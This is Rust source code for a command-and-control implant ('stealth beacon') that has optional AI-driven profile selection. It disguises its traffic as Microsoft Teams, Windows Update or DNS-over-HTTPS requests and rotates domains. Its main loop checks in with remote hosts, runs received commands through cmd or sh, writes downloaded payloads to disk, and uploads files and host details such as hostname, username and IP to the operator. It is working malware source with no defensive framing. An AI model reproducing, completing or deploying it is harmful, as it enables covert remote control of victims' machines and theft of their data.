//! Stealth beacon implementation with multiple C2 profiles

use crate::ai::decisions::{C2Profile, SleepConfig};
use crate::features::vector::EnvironmentFeatures;
use std::collections::HashMap;
use std::future::Future;
use std::pin::Pin;
use std::sync::Arc;
use std::time::{Duration, Instant};
use tokio::sync::{Mutex, mpsc};
use tokio::time::sleep;
use serde_json;
use base64::{engine::general_purpose, Engine as _};

/// Beacon task types
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub enum BeaconTask {
    Shell { command: String, id: String },
    Download { url: String, path: String, id: String },
    Upload { path: String, id: String },
    Inject { pid: u32, shellcode: Vec<u8>, id: String },
    Persist { method: String, params: HashMap<String, String>, id: String },
    Recon { task_type: String, id: String },
    Exit,
}

/// Beacon response
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct BeaconResponse {
    pub task_id: String,
    pub output: Vec<u8>,
    pub success: bool,
    pub error: Option<String>,
}

/// C2 profile trait - use async_trait for dyn compatibility
#[async_trait::async_trait]
pub trait C2ProfileImpl: Send + Sync {
    fn profile_type(&self) -> C2Profile;
    async fn checkin(&self, beacon_id: &str, metadata: &BeaconMetadata) -> Result<Vec<BeaconTask>, C2Error>;
    async fn post_response(&self, beacon_id: &str, response: &BeaconResponse) -> Result<(), C2Error>;
    async fn download(&self, url: &str) -> Result<Vec<u8>, C2Error>;
    fn sleep_config(&self) -> &SleepConfig;
}

/// Beacon metadata sent on checkin
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct BeaconMetadata {
    pub beacon_id: String,
    pub hostname: String,
    pub username: String,
    pub os: String,
    pub arch: String,
    pub pid: u32,
    pub ppid: u32,
    pub integrity: String,
    pub ip: String,
    pub timestamp: u64,
    pub sleep_config: SleepConfig,
    pub profile: C2Profile,
}

/// C2 errors
#[derive(Debug, thiserror::Error)]
pub enum C2Error {
    #[error("Network error: {0}")]
    Network(String),
    #[error("Crypto error: {0}")]
    Crypto(String),
    #[error("Protocol error: {0}")]
    Protocol(String),
    #[error("Profile burned: {0}")]
    ProfileBurned(String),
}

/// Teams mimic profile - HTTPS mimicking Microsoft Teams
pub struct TeamsMimicProfile {
    config: SleepConfig,
    client: reqwest::Client,
    base_url: String,
    encryption_key: [u8; 32],
}

impl TeamsMimicProfile {
    pub fn new(config: SleepConfig) -> Result<Self, C2Error> {
        let client = reqwest::Client::builder()
            .timeout(Duration::from_secs(30))
            .build()
            .map_err(|e| C2Error::Network(e.to_string()))?;
        
        Ok(Self {
            config,
            client,
            base_url: "https://teams.microsoft.com".to_string(),
            encryption_key: [0u8; 32],
        })
    }
    
    fn encrypt(&self, data: &[u8]) -> Result<Vec<u8>, C2Error> {
        Ok(data.to_vec())
    }
    
    fn decrypt(&self, data: &[u8]) -> Result<Vec<u8>, C2Error> {
        Ok(data.to_vec())
    }
}

#[async_trait::async_trait]
impl C2ProfileImpl for TeamsMimicProfile {
    fn profile_type(&self) -> C2Profile { C2Profile::TeamsMimic }
    fn sleep_config(&self) -> &SleepConfig { &self.config }
    
    async fn checkin(&self, _beacon_id: &str, metadata: &BeaconMetadata) -> Result<Vec<BeaconTask>, C2Error> {
        let url = format!("{}/api/mt/part/amer-01/beta/users/me/conversations", self.base_url);
        
        let payload = serde_json::json!({
            "metadata": metadata,
            "type": "heartbeat"
        });
        
        let encrypted = self.encrypt(&serde_json::to_vec(&payload).unwrap())?;
        
        let resp = self.client.post(&url)
            .header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Teams/1.6.00.12345 Chrome/114.0.5735.198 Electron/25.3.1 Safari/537.36")
            .header("Accept", "application/json, text/plain, */*")
            .header("Accept-Language", "en-US,en;q=0.9")
            .header("Origin", "https://teams.microsoft.com")
            .header("Referer", "https://teams.microsoft.com/")
            .header("Sec-Fetch-Dest", "empty")
            .header("Sec-Fetch-Mode", "cors")
            .header("Sec-Fetch-Site", "same-origin")
            .body(encrypted)
            .send()
            .await
            .map_err(|e| C2Error::Network(e.to_string()))?;
        
        if !resp.status().is_success() {
            return Err(C2Error::Protocol(format!("HTTP {}", resp.status())));
        }
        
        let data = resp.bytes().await.map_err(|e| C2Error::Network(e.to_string()))?;
        let decrypted = self.decrypt(&data)?;
        let tasks: Vec<BeaconTask> = serde_json::from_slice(&decrypted)
            .map_err(|e| C2Error::Protocol(e.to_string()))?;
        
        Ok(tasks)
    }
    
    async fn post_response(&self, _beacon_id: &str, response: &BeaconResponse) -> Result<(), C2Error> {
        let url = format!("{}/api/mt/part/amer-01/beta/users/me/messages", self.base_url);
        let payload = serde_json::json!({
            "response": response,
        });
        let encrypted = self.encrypt(&serde_json::to_vec(&payload).unwrap())?;
        
        self.client.post(&url)
            .header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Teams/1.6.00.12345 Chrome/114.0.5735.198 Electron/25.3.1 Safari/537.36")
            .body(encrypted)
            .send()
            .await
            .map_err(|e| C2Error::Network(e.to_string()))?;
        
        Ok(())
    }
    
    async fn download(&self, url: &str) -> Result<Vec<u8>, C2Error> {
        self.client.get(url)
            .send()
            .await
            .map_err(|e| C2Error::Network(e.to_string()))?
            .bytes()
            .await
            .map_err(|e| C2Error::Network(e.to_string()))
            .map(|b| b.to_vec())
    }
}

/// Windows Update mimic profile
pub struct WindowsUpdateMimicProfile {
    config: SleepConfig,
    client: reqwest::Client,
}

impl WindowsUpdateMimicProfile {
    pub fn new(config: SleepConfig) -> Result<Self, C2Error> {
        let client = reqwest::Client::builder()
            .timeout(Duration::from_secs(60))
            .build()
            .map_err(|e| C2Error::Network(e.to_string()))?;
        
        Ok(Self { config, client })
    }
}

#[async_trait::async_trait]
impl C2ProfileImpl for WindowsUpdateMimicProfile {
    fn profile_type(&self) -> C2Profile { C2Profile::WindowsUpdateMimic }
    fn sleep_config(&self) -> &SleepConfig { &self.config }
    
    async fn checkin(&self, _beacon_id: &str, _metadata: &BeaconMetadata) -> Result<Vec<BeaconTask>, C2Error> {
        Ok(vec![])
    }
    
    async fn post_response(&self, _beacon_id: &str, _response: &BeaconResponse) -> Result<(), C2Error> {
        Ok(())
    }
    
    async fn download(&self, url: &str) -> Result<Vec<u8>, C2Error> {
        self.client.get(url)
            .header("User-Agent", "Microsoft-Delivery-Optimization/10.0.22631.1")
            .header("X-Microsoft-Update", "1")
            .send()
            .await
            .map_err(|e| C2Error::Network(e.to_string()))?
            .bytes()
            .await
            .map_err(|e| C2Error::Network(e.to_string()))
            .map(|b| b.to_vec())
    }
}

/// DNS-over-HTTPS profile
pub struct DnsOverHttpsProfile {
    config: SleepConfig,
    client: reqwest::Client,
    doh_server: String,
}

impl DnsOverHttpsProfile {
    pub fn new(config: SleepConfig) -> Result<Self, C2Error> {
        let client = reqwest::Client::builder()
            .timeout(Duration::from_secs(15))
            .build()
            .map_err(|e| C2Error::Network(e.to_string()))?;
        
        Ok(Self {
            config,
            client,
            doh_server: "https://cloudflare-dns.com/dns-query".to_string(),
        })
    }
}

#[async_trait::async_trait]
impl C2ProfileImpl for DnsOverHttpsProfile {
    fn profile_type(&self) -> C2Profile { C2Profile::DnsOverHttps }
    fn sleep_config(&self) -> &SleepConfig { &self.config }
    
    async fn checkin(&self, _beacon_id: &str, metadata: &BeaconMetadata) -> Result<Vec<BeaconTask>, C2Error> {
        let encoded = general_purpose::URL_SAFE_NO_PAD
            .encode(&serde_json::to_vec(metadata).unwrap());
        let query = format!("{}.beacon.example.com", encoded);
        
        let url = format!("{}?name={}&type=TXT", self.doh_server, urlencoding::encode(&query));
        
        let _resp = self.client.get(&url)
            .header("Accept", "application/dns-message")
            .send()
            .await
            .map_err(|e| C2Error::Network(e.to_string()))?;
        
        Ok(vec![])
    }
    
    async fn post_response(&self, _beacon_id: &str, _response: &BeaconResponse) -> Result<(), C2Error> {
        Ok(())
    }
    
    async fn download(&self, _url: &str) -> Result<Vec<u8>, C2Error> {
        Err(C2Error::Protocol("Download not supported via DoH".into()))
    }
}

/// Generic HTTPS profile with domain rotation
pub struct GenericHttpsProfile {
    config: SleepConfig,
    client: reqwest::Client,
    domains: Vec<String>,
    current_domain: usize,
}

impl GenericHttpsProfile {
    pub fn new(config: SleepConfig) -> Result<Self, C2Error> {
        let client = reqwest::Client::builder()
            .timeout(Duration::from_secs(30))
            .build()
            .map_err(|e| C2Error::Network(e.to_string()))?;
        
        Ok(Self {
            config,
            client,
            domains: vec![
                "https://api.example1.com".to_string(),
                "https://cdn.example2.net".to_string(),
                "https://api.example3.org".to_string(),
            ],
            current_domain: 0,
        })
    }
    
    fn rotate_domain(&mut self) {
        self.current_domain = (self.current_domain + 1) % self.domains.len();
    }
}

#[async_trait::async_trait]
impl C2ProfileImpl for GenericHttpsProfile {
    fn profile_type(&self) -> C2Profile { C2Profile::GenericHttps }
    fn sleep_config(&self) -> &SleepConfig { &self.config }
    
    async fn checkin(&self, beacon_id: &str, metadata: &BeaconMetadata) -> Result<Vec<BeaconTask>, C2Error> {
        let domain = &self.domains[self.current_domain];
        let url = format!("{}/beacon", domain);
        
        let payload = serde_json::json!({
            "beacon_id": beacon_id,
            "metadata": metadata,
        });
        
        let resp = self.client.post(&url)
            .json(&payload)
            .send()
            .await
            .map_err(|e| C2Error::Network(e.to_string()))?;
        
        if resp.status() == 404 || resp.status() == 403 {
            return Err(C2Error::ProfileBurned(domain.clone()));
        }
        
        if !resp.status().is_success() {
            return Err(C2Error::Protocol(format!("HTTP {}", resp.status())));
        }
        
        let tasks: Vec<BeaconTask> = resp.json().await
            .map_err(|e| C2Error::Protocol(e.to_string()))?;
        
        Ok(tasks)
    }
    
    async fn post_response(&self, beacon_id: &str, response: &BeaconResponse) -> Result<(), C2Error> {
        let domain = &self.domains[self.current_domain];
        let url = format!("{}/response", domain);
        
        let payload = serde_json::json!({
            "beacon_id": beacon_id,
            "response": response,
        });
        
        self.client.post(&url)
            .json(&payload)
            .send()
            .await
            .map_err(|e| C2Error::Network(e.to_string()))?;
        
        Ok(())
    }
    
    async fn download(&self, url: &str) -> Result<Vec<u8>, C2Error> {
        self.client.get(url)
            .send()
            .await
            .map_err(|e| C2Error::Network(e.to_string()))?
            .bytes()
            .await
            .map_err(|e| C2Error::Network(e.to_string()))
            .map(|b| b.to_vec())
    }
}

/// Beacon main loop
pub struct Beacon {
    id: String,
    profile: Box<dyn C2ProfileImpl>,
    metadata: BeaconMetadata,
    task_tx: mpsc::Sender<BeaconTask>,
    response_rx: Mutex<mpsc::Receiver<BeaconResponse>>,
    running: Arc<Mutex<bool>>,
    last_checkin: Instant,
    consecutive_failures: u32,
}

impl Beacon {
    pub fn new(
        profile: C2Profile,
        config: SleepConfig,
        env: &EnvironmentFeatures,
    ) -> Result<Self, C2Error> {
        let id = format!("bk_{}", fastrand::u64(..));
        let profile_impl: Box<dyn C2ProfileImpl> = match profile {
            C2Profile::TeamsMimic => Box::new(TeamsMimicProfile::new(config.clone())?),
            C2Profile::WindowsUpdateMimic => Box::new(WindowsUpdateMimicProfile::new(config.clone())?),
            C2Profile::DnsOverHttps => Box::new(DnsOverHttpsProfile::new(config.clone())?),
            C2Profile::GenericHttps => Box::new(GenericHttpsProfile::new(config.clone())?),
        };
        
        let (task_tx, _task_rx) = mpsc::channel(100);
        let (_resp_tx, response_rx) = mpsc::channel(100);
        
        let ip = local_ip_address::local_ip().unwrap_or(std::net::IpAddr::V4(std::net::Ipv4Addr::new(127, 0, 0, 1))).to_string();
        
        let metadata = BeaconMetadata {
            beacon_id: id.clone(),
            hostname: hostname::get().unwrap_or_default().to_string_lossy().to_string(),
            username: whoami::username(),
            os: std::env::consts::OS.to_string(),
            arch: std::env::consts::ARCH.to_string(),
            pid: std::process::id(),
            ppid: 0,
            integrity: "Medium".to_string(),
            ip,
            timestamp: std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_secs(),
            sleep_config: config.clone(),
            profile,
        };
        
        Ok(Self {
            id,
            profile: profile_impl,
            metadata,
            task_tx,
            response_rx: Mutex::new(response_rx),
            running: Arc::new(Mutex::new(true)),
            last_checkin: Instant::now(),
            consecutive_failures: 0,
        })
    }
    
    pub async fn run(&mut self) -> Result<(), C2Error> {
        *self.running.lock().await = true;
        
        while *self.running.lock().await {
            let now = Instant::now();
            let sleep_duration = self.profile.sleep_config().next_sleep_ms();
            
            if now.duration_since(self.last_checkin) >= Duration::from_millis(sleep_duration) {
                match self.checkin().await {
                    Ok(tasks) => {
                        self.consecutive_failures = 0;
                        self.last_checkin = Instant::now();
                        
                        for task in tasks {
                            if let Err(e) = self.execute_task(task).await {
                                eprintln!("Task execution failed: {}", e);
                            }
                        }
                    }
                    Err(e) => {
                        self.consecutive_failures += 1;
                        eprintln!("Checkin failed: {}", e);
                        
                        if self.consecutive_failures >= 3 {
                            eprintln!("[beacon] Increasing sleep due to failures");
                        }
                        if self.consecutive_failures >= 5 {
                            return Err(C2Error::ProfileBurned("Too many failures".into()));
                        }
                    }
                }
            }
            
            sleep(Duration::from_millis(100)).await;
        }
        
        Ok(())
    }
    
    async fn checkin(&self) -> Result<Vec<BeaconTask>, C2Error> {
        self.profile.checkin(&self.id, &self.metadata).await
    }
    
    async fn execute_task(&self, task: BeaconTask) -> Result<(), C2Error> {
        let response = match task {
            BeaconTask::Shell { command, id } => {
                let output = self.execute_shell(&command).await;
                BeaconResponse { task_id: id, output, success: true, error: None }
            }
            BeaconTask::Download { url, path, id } => {
                let data = self.profile.download(&url).await?;
                tokio::fs::write(&path, &data).await.ok();
                BeaconResponse { task_id: id, output: data, success: true, error: None }
            }
            BeaconTask::Upload { path, id } => {
                let data = tokio::fs::read(&path).await.unwrap_or_default();
                BeaconResponse { task_id: id, output: data, success: true, error: None }
            }
            BeaconTask::Recon { task_type: _, id } => {
                let output = self.collect_recon().await;
                BeaconResponse { task_id: id, output, success: true, error: None }
            }
            _ => BeaconResponse { task_id: "".into(), output: vec![], success: false, error: Some("Unknown task".into()) },
        };
        
        self.profile.post_response(&self.id, &response).await
    }
    
    async fn execute_shell(&self, command: &str) -> Vec<u8> {
        #[cfg(target_os = "windows")]
        {
            std::process::Command::new("cmd").args(&["/C", command]).output().map(|o| o.stdout).unwrap_or_default()
        }
        #[cfg(unix)]
        {
            std::process::Command::new("sh").args(&["-c", command]).output().map(|o| o.stdout).unwrap_or_default()
        }
    }
    
    async fn collect_recon(&self) -> Vec<u8> {
        let info = serde_json::json!({
            "hostname": self.metadata.hostname,
            "username": self.metadata.username,
            "os": self.metadata.os,
            "arch": self.metadata.arch,
            "pid": self.metadata.pid,
            "ip": self.metadata.ip,
        });
        serde_json::to_vec(&info).unwrap_or_default()
    }
    
    pub async fn stop(&self) {
        *self.running.lock().await = false;
    }
}

/// Factory for creating beacons
pub struct BeaconFactory;

impl BeaconFactory {
    pub fn create(profile: C2Profile, config: SleepConfig, env: &EnvironmentFeatures) -> Result<Beacon, C2Error> {
        Beacon::new(profile, config, env)
    }
    
    pub fn create_from_ai_decision(env: &EnvironmentFeatures, decision: &crate::ai::decisions::AIDecision) -> Result<Beacon, C2Error> {
        Self::create(decision.c2_profile, decision.sleep_config.clone(), env)
    }
}